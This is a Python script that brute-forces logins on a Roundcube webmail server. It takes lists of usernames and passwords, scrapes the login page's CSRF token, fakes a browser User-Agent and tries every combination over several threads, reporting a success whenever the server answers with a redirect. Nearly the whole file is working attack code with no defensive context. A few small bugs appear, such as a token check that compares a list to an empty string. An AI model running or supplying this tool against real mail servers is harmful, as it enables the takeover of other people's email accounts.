import argparse
import os
import sys
import requests
import re
from multiprocessing.dummy import Pool as ThreadPool


settings = {
    "threads" : 3
}

headers = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:47.0) Gecko/20100101 Firefox/47.0',
    'Accept' : 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8'
}

def load_values(value):
    if os.path.isfile(value):
        return open(value).read().strip().split('\n')
    return [value]

if (len(sys.argv) > 1):
    parser = argparse.ArgumentParser(description='Roundcube brute forcer')
    parser.add_argument('--url', type=str, required=True,
                        help='roundcube application URL')
    parser.add_argument('-u', type=str, required=True,
                        help='username or file of usernames')
    parser.add_argument('-p', type=str, required=True,
                        help='password or file of passwords')
    parser.add_argument('-t', type=int, default=3,
                        help='number of threads (default: 3)')

    args = parser.parse_args()
    settings["url"] = args.url.rstrip('/') + '/'
    settings["threads"] = args.t
    settings["usernames"] = load_values(args.u)
    settings["passwords"] = load_values(args.p)

def parse_token(text):
    pattern = 'request_token":"(.*)"}'
    token = re.findall(pattern, text)
    return token


def brute(combo):
    login, password = combo
    for attempt in range(3):
        try:
            url = settings['url']
            r = requests.get(url, timeout=15)
            cookies = r.cookies
            token = parse_token(r.text)
            r = requests.post(url + '?_task=login',
                              data={"_token": token, "_task": "login", "_action": "login", "_timezone": "Europe/Moscow",
                                    "_url": "", "_user": login, "_pass": password}, headers=headers, cookies=cookies,
                              allow_redirects=False, timeout=15)

            if (r.status_code == 302):
                print("Success with %s:%s" % (login, password), flush=True)
            return
        except Exception:
            continue

def verify():
    try:
        url = settings['url']
        r = requests.get(url, timeout=10)
        token = parse_token(r.text)
        if(token == ""):
            return False
        return True
    except Exception:
        return False

if __name__ == "__main__":
    usernames = settings['usernames']
    passwords = settings['passwords']
    combos = [(user, pw) for pw in passwords for user in usernames]

    if(not verify()):
        print("Target unreachable")
        sys.exit()

    print("Bruting %d combinations (%d users x %d passwords)..." % (len(combos), len(usernames), len(passwords)), flush=True)
    pool = ThreadPool(settings['threads'])
    results = pool.map(brute, combos)
    pool.close()
    pool.join()
